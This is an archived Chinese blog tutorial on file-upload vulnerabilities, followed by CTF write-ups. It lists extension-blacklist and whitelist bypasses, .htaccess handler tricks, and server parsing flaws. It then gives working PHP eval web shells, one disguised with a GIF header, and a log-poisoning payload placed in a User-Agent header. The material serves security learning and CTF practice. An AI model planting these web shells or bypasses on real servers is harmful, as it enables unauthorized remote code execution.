---
title: Web入门-文件上传
author: Monoceros406
blog_name: The Blog of Monoceros406
blog_url: https://monoceros406.github.io/
source_url: https://monoceros406.github.io/2023/12/02/Web%E5%85%A5%E9%97%A8-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0
published_at: '2023-12-02'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
summary: Web入门-文件上传MIME类型12345678.html:text/html.txt:text/plain.pdf:application/pdf.word:application/msword.png:image/png.gif:image/gif.mpg
  .mpeg:video/mpeg.avi:video/x-...
license: 版权归原作者所有
content_hash: sha256:70fd5b94a45a4904a0576d729aa14fde9e4c90ba91e595be78b7574947861d64
---

> **原文标题**：Web入门-文件上传
> **作者 / 博客**：Monoceros406（[The Blog of Monoceros406](https://monoceros406.github.io/)）
> **原文链接**：<https://monoceros406.github.io/2023/12/02/Web%E5%85%A5%E9%97%A8-%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0>
> **发布日期**：2023-12-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## MIME类型

```
.html:text/html
.txt:text/plain
.pdf:application/pdf
.word:application/msword
.png:image/png
.gif:image/gif
.mpg .mpeg:video/mpeg
.avi:video/x-msvideo
```

## 黑名单绕过

```
后缀大小写绕过：.Php
空格绕过：.php
点绕过：.php.（Windows系统文件名特性会自动去掉后缀名最后.）
::$DATA绕过：Windows下NTFS文件系统特性
Apache解析漏洞：解析文件从右往左判断，不可解析再往左判断，例如：aa.php.owf.rar
.htaccess文件：以php的方式解析，例如：
	<FilesMatch "as.png">
	SetHandler application/x-httpd-php
	</FilesMatch>
```

## 白名单绕过

```
%00与0x00绕过：as.php%00.png
```

常见文件幻数：

jpg:FF D8 FF E0 00 10 4A 46 49 46

git:47 49 46 38 39 61

## Web解析漏洞

### Apache解析漏洞

test.php.qwe.asd

### IIS 6.0解析漏洞

目录解析：[www.xxx.com/xx.asp/xx.jpg](http://www.xxx.com/xx.asp/xx.jpg) 默认.asp目录下文件解析成asp文件。

文件解析：[www.xxx.com/xx.asp;.jpg](http://www.xxx.com/xx.asp;.jpg) 不解析;后面内容，被解析成asp文件。

### IIS 7.0解析漏洞

任意文件名/任意文件名.php

### Nginx解析漏洞

一种同上，另一种：任意文件名%00.php

## 做题

### [SWPUCTF 2021 新生赛]easyupload3.0

上传文件“.htaccess”，内容为：

```
<FilesMatch "1.jpg">
    SetHandler application/x-httpd-php
</FilesMatch>
```

此时upload路由下匹配文件名“1.jpg”的文件将会被当作php解析。

再上传文件”1.jpg“，内容为：

```php
<?php @eval($_POST['a']);?>
```

拿Antsword去连。

## [GXYCTF 2019]BabyUpload

上传.htaccess，Content-Type改为image/jpeg：

```xml
<FilesMatch "1.png">
    SetHandler application/x-httpd-php
</FilesMatch>
```

更改同上，上传“1.png”文件：

```html
GIF89a
<script language='php'>
    @eval($_POST["a"]);
</script>
```

拿Antsword连。

## [HNCTF 2022 WEEK2]easy_include

```php
<?php
//WEB手要懂得搜索

if(isset($_GET['file'])){
    $file = $_GET['file'];
    if(preg_match("/php|flag|data|\~|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\-|\_|\+|\=/i", $file)){
        die("error");
    }
    include($file);
}else{
    highlight_file(__FILE__);
}
```

用Wappalyzer检测到中间件Nginx，文件包含读：

```
http://node5.anna.nssctf.cn:29413/?file=/var/log/nginx/access.log
```

看到里面一堆UA头，就把马写在UA请求头上：

```
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0<?php @eval($_POST['cmd']);?>
```

蚁剑连上去即可。
